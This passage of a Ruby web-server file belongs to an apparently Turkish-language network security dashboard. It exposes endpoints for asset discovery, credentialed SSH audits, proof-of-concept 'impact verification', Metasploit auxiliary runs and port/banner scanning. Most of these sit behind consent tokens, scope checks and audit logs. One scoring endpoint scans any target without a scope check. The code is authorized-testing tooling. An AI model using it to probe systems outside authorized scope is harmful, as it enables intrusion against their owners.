    def self.start_shannon_scan(body)
      NetworkAnalyzer::ShannonRunner.start(
        body, state: STATE, mutex: STATE_MUTEX,
        broadcast: ->(event, data) { NetworkAnalyzer::DashboardServer.broadcast(event, data) },
        audit: lambda do |payload|
          begin
            NetworkAnalyzer::AuthzScope.audit_action(**payload)
          rescue
            nil
          end
        end
      )
    end

    get '/api/shannon/status' do
      content_type :json
      NetworkAnalyzer::ShannonRunner.status(force: params[:refresh].to_s == '1').to_json
    end

    post '/api/shannon/start' do
      content_type :json
      result = NetworkAnalyzer::DashboardServer.start_shannon_scan(json_body)
      result.to_json
    end

    get '/api/shannon/status/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { (STATE[:shannon_tasks] || {})[params[:task_id]] }
      task ? task.to_json : { error: 'task_not_found' }.to_json
    end

    get '/api/shannon/results/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { (STATE[:shannon_tasks] || {})[params[:task_id]] }
      task ? task.to_json : { error: 'task_not_found' }.to_json
    end

    post '/api/shannon/cancel/:task_id' do
      content_type :json
      NetworkAnalyzer::ShannonRunner.cancel(
        params[:task_id], state: STATE, mutex: STATE_MUTEX,
        broadcast: ->(event, data) { NetworkAnalyzer::DashboardServer.broadcast(event, data) }
      ).to_json
    end

    get '/api/shannon/report/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { (STATE[:shannon_tasks] || {})[params[:task_id]] }
      return { ok: false, reason: 'task_not_found' }.to_json unless task
      artifacts = Array(task[:artifacts])
      md = artifacts.find { |a| a[:type] == 'markdown' && File.basename(a[:path]).include?('Report') } ||
           artifacts.find { |a| a[:type] == 'markdown' }
      markdown = if md && File.file?(md[:path]) && File.size(md[:path]) <= 500_000
                   File.read(md[:path], encoding: 'UTF-8')
                 end
      { ok: true, task_id: task[:task_id], status: task[:status],
        artifacts: artifacts, markdown: markdown }.to_json
    end

    # ==========================================
    # ASSETS / ASSET INVENTORY — GERÇEK GÖZLEMLERİN BİRLEŞİMİ
    # ==========================================

    get '/api/assets' do
      content_type :json
      snapshot = STATE_MUTEX.synchronize { NetworkAnalyzer::AssetInventory.snapshot(STATE) }
      snapshot.to_json
    end

    get '/api/assets/status' do
      content_type :json
      NetworkAnalyzer::AssetInventory.status.to_json
    end

    post '/api/assets/refresh' do
      content_type :json
      task_id = SecureRandom.hex(8)
      results = {
        task_id: task_id, status: 'running', started_at: Time.now.iso8601,
        steps: [], assets_total: 0, simulated: false,
        source: 'local_asset_inventory'
      }
      STATE_MUTEX.synchronize do
        STATE[:asset_tasks][task_id] = results
        STATE[:active_scans][task_id] = {
          status: 'running', tool: 'assets', started: Time.now.to_f
        }
      end
      NetworkAnalyzer::DashboardServer.broadcast('assets_progress', { task_id: task_id, progress: 5, stage: 'queued' })

      Thread.new do
        begin
          if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            results[:status] = 'cancelled'
          else
            net = NetworkAnalyzer::DashboardServer.discover_current_network
            results[:steps] << { stage: 'network', status: 'completed', detail: net[:network].to_s }
            NetworkAnalyzer::DashboardServer.broadcast('assets_progress', { task_id: task_id, progress: 30, stage: 'network' })

            devices = NetworkAnalyzer::DashboardServer.scan_network_devices(net)
            if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
              results[:status] = 'cancelled'
            else
              STATE_MUTEX.synchronize do
                STATE[:hosts] = {}
                devices.each { |d| STATE[:hosts][d[:ip]] = d }
                STATE[:current_network] = net
                STATE[:interface] = net[:interface] if net[:interface]
                STATE[:discovered_ips] = devices.map { |d| d[:ip] }
              end
              results[:steps] << { stage: 'discovery', status: 'completed', detail: "#{devices.length} cihaz" }
              NetworkAnalyzer::DashboardServer.broadcast('assets_progress', { task_id: task_id, progress: 80, stage: 'discovery' })

              snapshot = STATE_MUTEX.synchronize { NetworkAnalyzer::AssetInventory.snapshot(STATE) }
              results[:snapshot] = snapshot
              results[:assets_total] = snapshot[:total]
              results[:status] = 'completed'
              results[:steps] << { stage: 'inventory', status: 'completed', detail: "#{snapshot[:total]} varlık" }
            end
          end

          results[:end_time] = Time.now.iso8601
          STATE_MUTEX.synchronize { STATE[:asset_tasks][task_id] = results }
          if results[:status] == 'cancelled'
            NetworkAnalyzer::DashboardServer.broadcast('assets_cancelled', results)
          else
            NetworkAnalyzer::DashboardServer.broadcast('assets_complete', results)
          end
        rescue => e
          results[:status] = 'error'
          results[:error] = NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
          results[:end_time] = Time.now.iso8601
          STATE_MUTEX.synchronize { STATE[:asset_tasks][task_id] = results }
          NetworkAnalyzer::DashboardServer.broadcast('assets_error', results)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end

      { task_id: task_id, status: 'started' }.to_json
    end

    get '/api/assets/status/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { STATE[:asset_tasks][params[:task_id]] }
      task ? task.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    post '/api/assets/cancel/:task_id' do
      content_type :json
      id = params[:task_id]
      ok = STATE_MUTEX.synchronize do
        entry = STATE[:active_scans][id]
        if entry
          entry[:cancel] = true
          entry[:status] = 'cancelled'
        end
        if STATE[:asset_tasks][id]
          STATE[:asset_tasks][id][:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('assets_cancelled', { task_id: id, status: 'cancelled' }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # ==========================================
    # FINDINGS / VULNERABILITIES — GERÇEK MOTOR ÇIKTILARININ BİRLEŞİMİ
    # ==========================================

    get '/api/findings' do
      content_type :json
      snapshot = STATE_MUTEX.synchronize { NetworkAnalyzer::FindingAggregator.snapshot(STATE) }
      snapshot.to_json
    end

    get '/api/findings/status' do
      content_type :json
      NetworkAnalyzer::FindingAggregator.status.to_json
    end

    # ==========================================
    # COMPLIANCE / PATCH AUDIT — YEREL, SALT-OKUNUR, GERÇEK OS KOMUTLARI
    # ==========================================

    get '/api/compliance/status' do
      content_type :json
      NetworkAnalyzer::ComplianceAudit.status.to_json
    end

    # CREDENTIALED PATCH AUDIT — GERÇEK SSH, KASA + FEED FAIL-CLOSED
    get '/api/credentialed/status' do
      content_type :json
      status = if defined?(NetworkAnalyzer::CredentialedAudit)
                 NetworkAnalyzer::CredentialedAudit.status
               else
                 { credentialed: false, ssh_available: false, reason: 'credentialed_engine_unavailable', simulated: false }
               end
      status.to_json
    end

    # ── YETKİLİ HEDEF + KİMLİK YÖNETİMİ (tarayıcı) ──────────────────────────
    # Kapsam dosyası her istekte yeniden okunur; değişiklikler audit log'a gider.
    get '/api/authz/scope' do
      content_type :json
      NetworkAnalyzer::AuthzScope.status.to_json
    end

    get '/api/authz/audit' do
      content_type :json
      { entries: NetworkAnalyzer::AuthzScope.audit_tail(params[:limit] || 50) }.to_json
    end

    post '/api/authz/target' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::AuthzScope.add_target(body['target']).to_json
    end

    delete '/api/authz/target' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::AuthzScope.remove_target(body['target']).to_json
    end

    post '/api/authz/actions' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::AuthzScope.set_actions(body['actions']).to_json
    end

    # Profil listesi yalnızca meta veri döner; şifre/anahtar ASLA dönmez.
    get '/api/credentialed/profiles' do
      content_type :json
      { profiles: NetworkAnalyzer::CredentialedAudit.profiles,
        vault_loaded: NetworkAnalyzer::CredentialedAudit.vault[:loaded] }.to_json
    end

    post '/api/credentialed/profile' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      result = NetworkAnalyzer::CredentialedAudit.save_profile(body['name'], body)
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'credential_profile_saved',
        target: body['name'].to_s,
        result: { ok: result[:ok], reason: result[:reason], secret_returned: false }
      ) if result[:ok]
      result.to_json
    end

    delete '/api/credentialed/profile' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'credential_profile_deleted', target: body['name'].to_s,
        result: { secret_returned: false }
      )
      NetworkAnalyzer::CredentialedAudit.delete_profile(body['name']).to_json
    end

    # Doğrudan canlı SSH testi — aynı Nessus orkestratörünü kullanır (WS olayları dahil).
    post '/api/credentialed/run' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target specified' }.to_json if target.empty?

      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'credentialed')
      unless allowed
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'credentialed_denied', target: target, result: { detail: scope_info }
        )
        return { error: 'target_out_of_scope', target: target, detail: scope_info }.to_json
      end

      profile = body['profile'].to_s
      profile = 'auto' if profile.empty?
      task_id = NetworkAnalyzer::DashboardServer.nessus_scan(
        target, template: 'credentialed_patch', profile: profile,
        ports: body['ports'], timeout: body['timeout'] || 180
      )
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'credentialed_run', target: target, task_id: task_id,
        result: { template: 'credentialed_patch', profile: profile }
      )
      { task_id: task_id, status: 'started', target: target, profile: profile }.to_json
    end

    post '/api/compliance/scan' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      target = '127.0.0.1' if target.empty?
      profile = body['profile'].to_s.strip
      profile = 'auto' if profile.empty?
      profile = 'auto' unless NetworkAnalyzer::ComplianceAudit::PROFILES.any? { |p| p[:id] == profile }

      allowed, reason = NetworkAnalyzer::AuthzScope.authorized?(target, 'compliance')
      unless allowed
        return { error: 'target_out_of_scope', target: target, detail: reason, simulated: false }.to_json
      end

      local_targets = ['127.0.0.1', '::1', 'localhost'] +
                      Socket.ip_address_list.map { |a| a.ip_address.to_s }
      unless local_targets.include?(target) || local_targets.include?(target.downcase)
        return {
          error: 'remote_credentialed_not_implemented', target: target,
          detail: 'Uzaktan credentialed patch/compliance denetimi için kimlik bilgisi kasası ve patch feed gerekir. Yalnızca yerel hedefler desteklenir.',
          simulated: false
        }.to_json
      end

      task_id = SecureRandom.hex(8)
      audit = NetworkAnalyzer::AuthzScope.audit_action(
        action: 'compliance_scan', target: target, task_id: task_id, result: 'started'
      )
      unless audit[:logged]
        return { error: 'audit_log_unavailable', detail: audit[:error], simulated: false }.to_json
      end

      results = {
        task_id: task_id, target: target, profile: profile, status: 'running',
        started_at: Time.now.iso8601, steps: [], simulated: false,
        source: 'local_compliance_audit'
      }
      STATE_MUTEX.synchronize do
        STATE[:compliance_tasks][task_id] = results
        STATE[:active_scans][task_id] = {
          status: 'running', tool: 'compliance', target: target, started: Time.now.to_f
        }
      end
      NetworkAnalyzer::DashboardServer.broadcast('compliance_progress', {
        task_id: task_id, progress: 5, stage: 'queued'
      })

      Thread.new do
        begin
          on_progress = lambda do |p|
            step = {
              stage: p[:stage], progress: p[:progress], detail: p[:detail], at: Time.now.iso8601
            }
            STATE_MUTEX.synchronize do
              results[:steps] << step
              STATE[:compliance_tasks][task_id] = results
            end
            NetworkAnalyzer::DashboardServer.broadcast('compliance_progress', p.merge(task_id: task_id))
          end

          final = NetworkAnalyzer::ComplianceAudit.run(
            target: target,
            profile: profile,
            task_id: task_id,
            cancelled: lambda { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) },
            on_progress: on_progress
          )
          results.merge!(final)
          results[:end_at] = Time.now.iso8601
          STATE_MUTEX.synchronize { STATE[:compliance_tasks][task_id] = results }

          if results[:status] == 'cancelled'
            NetworkAnalyzer::DashboardServer.broadcast('compliance_cancelled', results)
          else
            NetworkAnalyzer::DashboardServer.broadcast('compliance_complete', results)
          end
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'compliance_complete', target: target, task_id: task_id,
            result: { status: results[:status], overall: results[:overall], counts: results[:counts] }
          )
        rescue => e
          results[:status] = 'error'
          results[:error] = NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
          results[:end_at] = Time.now.iso8601
          STATE_MUTEX.synchronize { STATE[:compliance_tasks][task_id] = results }
          NetworkAnalyzer::DashboardServer.broadcast('compliance_error', results)
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'compliance_error', target: target, task_id: task_id, result: results[:error]
          )
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end

      { task_id: task_id, status: 'started', target: target, profile: profile }.to_json
    end

    get '/api/compliance/status/:task_id' do
      content_type :json
      task = STATE_MUTEX.synchronize { STATE[:compliance_tasks][params[:task_id]] }
      task ? task.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    post '/api/compliance/cancel/:task_id' do
      content_type :json
      id = params[:task_id]
      ok = STATE_MUTEX.synchronize do
        entry = STATE[:active_scans][id]
        if entry
          entry[:cancel] = true
          entry[:status] = 'cancelled'
        end
        if STATE[:compliance_tasks][id]
          STATE[:compliance_tasks][id][:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('compliance_cancelled', { task_id: id, status: 'cancelled' }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # ==========================================
    # IMPACT VERIFICATION — GERÇEK PoC, AÇIK ONAY, FAIL-CLOSED
    # Yıkıcı kalıcı kod YOK. Yalnızca gerçek istek + gerçek kanıt.
    # ==========================================

    # Büyük yasal uyarı metni ve onay kutuları (önceden okunur, kapı değildir)
    get '/api/impact/notice' do
      content_type :json
      NetworkAnalyzer::ImpactAuthorization.notice.to_json
    end

    # Açık onay: 4 kutu + operatör/ANONYMOUS + hedefler zorunlu; ROE istenmez.
    # Kapsam dışı hedefe onay verilmez.
    post '/api/impact/authorize' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      raw_targets = Array(body['targets'])
      targets = raw_targets.flat_map { |t| t.to_s.split(/[\s,;]+/) }
                           .map(&:strip).reject(&:empty?).uniq
      return { accepted: false, reason: 'targets_required' }.to_json if targets.empty?

      targets.each do |t|
        allowed, info = NetworkAnalyzer::AuthzScope.authorized?(t, 'impact')
        return { accepted: false, reason: 'target_out_of_scope', target: t, detail: info }.to_json unless allowed
      end

      result = NetworkAnalyzer::ImpactAuthorization.accept(body.merge('targets' => targets))
      NetworkAnalyzer::AuthzScope.audit_action(
        action: 'impact_authorization',
        target: targets.join(','),
        result: { accepted: result[:accepted], reason: result[:reason], token: result[:token] }
      ) if result[:accepted]
      result.to_json
    end

    # Aktif onay durumu (token client'ın belleğinde tutulur)
    get '/api/impact/status' do
      content_type :json
      NetworkAnalyzer::ImpactAuthorization.status(params['token'].to_s).to_json
    end

    # Gerçek PoC çalıştırma — çift kapı: açık onay + yetki kapsamı
    post '/api/impact/run' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      token  = body['token'].to_s
      target = body['target'].to_s.strip
      return { status: 'denied', authorized: false, reason: 'token_required' }.to_json if token.empty?
      return { status: 'error', reason: 'target_required' }.to_json if target.empty?

      ok, info = NetworkAnalyzer::ImpactAuthorization.valid?(token, target: target)
      return { status: 'denied', authorized: false, reason: info }.to_json unless ok

      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'impact')
      return { status: 'denied', authorized: false, reason: scope_info }.to_json unless allowed

      poc_type = (body['poc_type'] || body['type'] || 'marker_reflection').to_s
      unless NetworkAnalyzer::ImpactVerification.supported.include?(poc_type)
        return { status: 'error', reason: "unsupported_poc_type: #{poc_type}" }.to_json
      end

      params_hash = if body['params'].is_a?(Hash)
                      body['params']
                    else
                      (JSON.parse(body['params'].to_s) rescue {})
                    end
      params_hash = {} unless params_hash.is_a?(Hash)

      task_id = SecureRandom.hex(8)
      consent_token = info.is_a?(Hash) ? info[:token].to_s : token
      audit_start = NetworkAnalyzer::AuthzScope.audit_action(
        action: 'impact_poc_start', target: target, task_id: task_id,
        result: { poc_type: poc_type, consent_token: consent_token }
      )
      return { status: 'error', reason: 'audit_write_failed' }.to_json unless audit_start[:logged]

      port = (body['port'] || 80).to_i
      path = body['path'].to_s.strip.empty? ? '/' : body['path'].to_s.strip
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'impact', target: target, started: Time.now.to_f }
        STATE[:impact_results][task_id] = {
          task_id: task_id, target: target, poc_type: poc_type,
          status: 'running', verified: false, simulated: false
        }
      end

      Thread.new do
        begin
          result = NetworkAnalyzer::ImpactVerification.run(
            type: poc_type, target: target, port: port, path: path,
            ssl: body['ssl'] == true, method: (body['method'] || 'GET').to_s,
            params: params_hash,
            inject_param: body['inject_param'], template: body['template'],
            cleanup_template: body['cleanup_template'], marker: body['marker'],
            username: body['username'], password: body['password'],
            file_path: body['file_path'], expected_sha256: body['expected_sha256'],
            timeout: (body['timeout'] || 3).to_i,
            cancelled: -> { NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id) },
            on_event: ->(e) { NetworkAnalyzer::DashboardServer.broadcast('impact_progress', e.merge(task_id: task_id)) }
          )
          cancelled = NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
          final = result.merge(
            task_id: task_id, target: target, poc_type: poc_type,
            consent_token: consent_token,
            status: cancelled ? 'cancelled' : (result[:error] ? 'error' : 'completed')
          )
          STATE_MUTEX.synchronize { STATE[:impact_results][task_id] = final }
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'impact_poc_result', target: target, task_id: task_id,
            result: { poc_type: poc_type, verified: final[:verified], status: final[:status] }
          )
          NetworkAnalyzer::ImpactAuthorization.audit_poc(
            token: token, target: target, poc_type: poc_type,
            verified: final[:verified], task_id: task_id
          )
          NetworkAnalyzer::DashboardServer.broadcast(cancelled ? 'impact_cancelled' : 'impact_complete', final)
        rescue => e
          cancelled = NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
          err = {
            task_id: task_id, target: target, poc_type: poc_type,
            status: cancelled ? 'cancelled' : 'error', verified: false, simulated: false,
            reason: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
          }
          STATE_MUTEX.synchronize { STATE[:impact_results][task_id] = err }
          NetworkAnalyzer::DashboardServer.broadcast(cancelled ? 'impact_cancelled' : 'impact_complete', err)
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end

      { task_id: task_id, status: 'started', target: target, poc_type: poc_type }.to_json
    end

    get '/api/impact/status/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      r = STATE_MUTEX.synchronize { STATE[:impact_results][id] }
      r ? r.to_json : { status: 'error', reason: 'task_not_found' }.to_json
    end

    post '/api/impact/cancel/:task_id' do
      content_type :json
      id = params[:task_id].to_s
      ok = STATE_MUTEX.synchronize do
        st = STATE[:active_scans][id]
        if st
          st[:cancel] = true
          st[:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('impact_cancelled', { task_id: id, status: 'cancelled' }) if ok
      { task_id: id, status: ok ? 'cancelled' : 'not_running' }.to_json
    end

    # /api/msf — metasploit/auxiliary (POST)
    post '/api/msf' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      body   = {} unless body.is_a?(Hash)
      target = safe_target(body['target'])
      return { error: 'invalid_target' }.to_json unless target
      opts_body = body['options'].is_a?(Hash) ? body['options'] : {}
      scan_type = opts_body['scan_type'] || opts_body['module'] ||
                  body['module'] || body['scan_type'] || 'scanner_port'
      module_name = NetworkAnalyzer::DashboardServer.normalize_auxiliary_module(scan_type, fallback: :scanner_port)
      msf_action = NetworkAnalyzer::DashboardServer.auxiliary_action_for(module_name)

      unless explicit_consent?(body)
        denial = consent_denied.merge(target: target, module: module_name, action: msf_action)
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'auxiliary_run', target: target,
            result: { status: 'denied', reason: 'consent_required', module: module_name.to_s,
                      action: msf_action, source: 'msf' }
          )
        rescue StandardError
          nil
        end
        return denial.to_json
      end

      allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, msf_action)
      unless allowed
        denial = {
          status: 'denied', reason: 'target_out_of_scope', error: 'target_out_of_scope',
          target: target, module: module_name, action: msf_action,
          detail: scope_info, simulated: false
        }
        begin
          NetworkAnalyzer::AuthzScope.audit_action(
            action: 'auxiliary_run', target: target,
            result: { status: 'denied', reason: 'target_out_of_scope', module: module_name.to_s,
                      action: msf_action, detail: scope_info.to_s[0, 160], source: 'msf' }
          )
        rescue StandardError
          nil
        end
        return denial.to_json
      end

      begin
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'auxiliary_run', target: target,
          result: { status: 'allowed', module: module_name.to_s, action: msf_action,
                    consent: true, authorized: true, source: 'msf' }
        )
      rescue StandardError
        nil
      end

      task_id = SecureRandom.hex(8)
      opts    = opts_body.transform_keys(&:to_sym).merge(
        task_id: task_id, consent: body['consent'], authorized: body['authorized']
      )
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'metasploit', module: module_name, target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          results = if module_name == :vuln
                      NetworkAnalyzer::DashboardServer.scan_vulnerabilities(target, nil, task_id)
                    else
                      NetworkAnalyzer::DashboardServer.run_auxiliary(module_name, target, opts)
                    end
          result_payload = results.merge(task_id: task_id, module: module_name, target: target)
          STATE_MUTEX.synchronize { STATE[:auxiliary_results][task_id.to_s] = result_payload }
          if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            NetworkAnalyzer::DashboardServer.broadcast('msf_cancelled', { task_id: task_id, module: module_name, target: target })
          else
            NetworkAnalyzer::DashboardServer.broadcast('msf_complete', result_payload)
            NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'metasploit', message: "#{module_name} tamamlandı: #{target}", type: 'warning' })
          end
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'metasploit', message: "Hata: #{NetworkAnalyzer::DashboardServer.safe_text(e.message, 160)}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started', module: module_name, target: target }.to_json
    end

    # /api/stress — eski paralel stress ucu kaldırıldı (410 Gone).
    post '/api/stress' do
      content_type :json
      status 410
      LEGACY_STRESS_REMOVED.to_json
    end

    # /api/remote — remote scan (POST alias)
    post '/api/remote' do
      content_type :json
      body      = JSON.parse(request.body.read) rescue {}
      target    = safe_target(body['target'])
      return { error: 'invalid_target' }.to_json unless target
      denied = scope_denied?(target, 'pivot')
      return denied.to_json if denied
      opts      = body['options'] || {}
      credentials = {}
      %w[username user].each do |key|
        value = (opts[key] || body[key]).to_s.strip
        credentials['username'] = value unless value.empty?
      end
      password = (opts['password'] || body['password']).to_s
      credentials['password'] = password unless password.empty?
      credentials = nil if credentials.empty?
      task_id   = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'remote', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          session_id = NetworkAnalyzer::DashboardServer.scan_remote_network(target, credentials, task_id, opts)
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'remote_test', message: "Remote scan başladı: #{target} (session: #{session_id})", type: 'info' })
        rescue => e
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'remote_test', message: "Hata: #{e.message}", type: 'error' })
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/security — security score (POST alias)
    post '/api/security' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'security', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          # Gerçek port/banner taraması + gerçek SecurityScorer değerlendirmesi.
          open_ports = []
          [21, 22, 23, 25, 80, 443, 445, 3306, 3389, 5432, 8080].each do |port|
            break if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            begin
              sock = Socket.tcp(target, port, connect_timeout: 1)
              sock.close
              open_ports << {
                port: port, service: NetworkAnalyzer::DashboardServer.guess_service(port),
                banner: NetworkAnalyzer::DashboardServer.safe_text(
                  NetworkAnalyzer::DashboardServer.grab_banner(target, port).to_s, 200
                )
              }
            rescue
            end
          end
          vulnerabilities = open_ports.flat_map do |p|
            NetworkAnalyzer::DashboardServer.check_service_vulns(p[:port], p[:banner])
              .map { |v| v.merge(port: p[:port]) }
          end
          scan_results = {
            interface: nil,
            network: { target: target, hosts: [target] },
            ports: { open_ports: open_ports }, vulnerabilities: vulnerabilities,
            dns: {}, http_tests: {}
          }
          scored = NetworkAnalyzer::SecurityScorer.calculate(scan_results)
          score  = scored[:overall_score]
          grade  = scored[:grade]
          result = {
            target: target, score: score, grade: grade,
            security_score: score, risk_score: (100 - score), method: 'security_scorer',
            risky_ports: open_ports.select { |p| [23, 21, 3389, 445].include?(p[:port]) }.map { |p| p[:port] },
            findings: scored[:findings], categories: scored[:categories],
            recommendations: scored[:recommendations]
          }
          if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            NetworkAnalyzer::DashboardServer.broadcast('security_cancelled', { task_id: task_id, target: target })
          else
            NetworkAnalyzer::DashboardServer.broadcast('security_result', result)
            NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'security_scorer', message: "#{target}: Security Score #{score}/100 (#{grade})", type: score > 70 ? 'success' : 'warning' })
          end
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'security_scorer', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # Gerçek threat intel: DNSBL + yerel IOC + opsiyonel AbuseIPDB/VirusTotal.
    # API anahtarı yoksa kaynak "unavailable" olarak açıkça raporlanır; sabit sonuç üretilmez.
    def self.http_json(url, headers = {}, timeout = 5)
      uri = URI.parse(url)
      http = Net::HTTP.new(uri.host, uri.port)
      http.use_ssl = (uri.scheme == 'https')
      http.open_timeout = timeout
      http.read_timeout = timeout
      req = Net::HTTP::Get.new(uri.request_uri)
      headers.each { |k, v| req[k] = v }
      res = http.request(req)
      body = res.body.to_s
      [res.code.to_i, body.empty? ? {} : JSON.parse(body)]
    rescue => e
      [nil, { 'error' => safe_text(e.message, 200) }]
    end

    def self.local_ioc_source(target, ips)
      path = File.expand_path('../../config/threat_indicators.json', __dir__)
      unless File.exist?(path)
        return { name: 'local_ioc', status: 'unavailable', malicious: false, confidence: 0,
                 detail: "#{path} bulunamadı; gerçek IOC listesi eklenmedi." }
      end
      data = JSON.parse(File.read(path)) rescue {}
      indicators = data['indicators'] || data[:indicators] || []
      indicators = [] unless indicators.is_a?(Array)
      host = target.to_s.downcase
      found = nil
      indicators.each do |ioc|
        value = ioc['value'].to_s.downcase
        next if value.empty?
        hit = case ioc['type'].to_s.downcase
              when 'ip'    then ips.any? { |ip| ip.to_s.downcase == value }
              when 'cidr'  then ips.any? { |ip| (IPAddr.new(value).include?(IPAddr.new(ip)) rescue false) }
              when 'domain' then host == value || host.end_with?(".#{value}")
              else false
              end
        if hit
          found = ioc
          break
        end
      end
      if found
        conf = { 'high' => 90, 'medium' => 70, 'low' => 40 }[found['severity'].to_s.downcase] || 70
        { name: 'local_ioc', status: 'listed', malicious: true, confidence: conf,
          detail: "IOC eşleşmesi: #{found['value']} (#{found['severity'] || 'unknown'})" }
      else
        { name: 'local_ioc', status: 'clean', malicious: false, confidence: 0,
          detail: "#{indicators.length} IOC kontrol edildi, eşleşme yok." }
      end
    rescue => e
      { name: 'local_ioc', status: 'error', malicious: false, confidence: 0,
        detail: safe_text(e.message, 200) }
    end

    def self.dnsbl_source(ip)
      unless ip && ip.match?(/\A(?:\d{1,3}\.){3}\d{1,3}\z/)
        return { name: 'dnsbl', status: 'skipped', malicious: false, confidence: 0,
                 detail: 'DNSBL yalnızca IPv4 adreslerinde çalışır.' }
      end
      zones = ENV.fetch('THREAT_DNSBL_ZONES', 'zen.spamhaus.org,bl.spamcop.net,dnsbl.sorbs.net')
                  .split(',').map(&:strip).reject(&:empty?)
      reversed = ip.split('.').reverse.join('.')
      listed = []
      errors = []
      zones.each do |zone|
        begin
          answer = Timeout.timeout(3) { Resolv.getaddress("#{reversed}.#{zone}") }.to_s
          listed << zone if answer.start_with?('127.')
        rescue Resolv::ResolvError
          # listelenmemiş
        rescue => e
          errors << "#{zone}: #{safe_text(e.message, 80)}"
        end
      end
      if listed.any?
        { name: 'dnsbl', status: 'listed', malicious: true, confidence: 75,
          detail: "Listelenen DNSBL: #{listed.join(', ')}" }
      elsif errors.any?
        { name: 'dnsbl', status: 'error', malicious: false, confidence: 0,
          detail: errors.join(' | ') }
      else
        { name: 'dnsbl', status: 'clean', malicious: false, confidence: 0,
          detail: "#{zones.length} DNSBL sorgulandı, listeleme yok." }
      end
    end

    def self.abuseipdb_source(ip)
      key = ENV['ABUSEIPDB_API_KEY']
      unless key && !key.strip.empty? && ip
        return { name: 'abuseipdb', status: 'unavailable', malicious: false, confidence: 0,
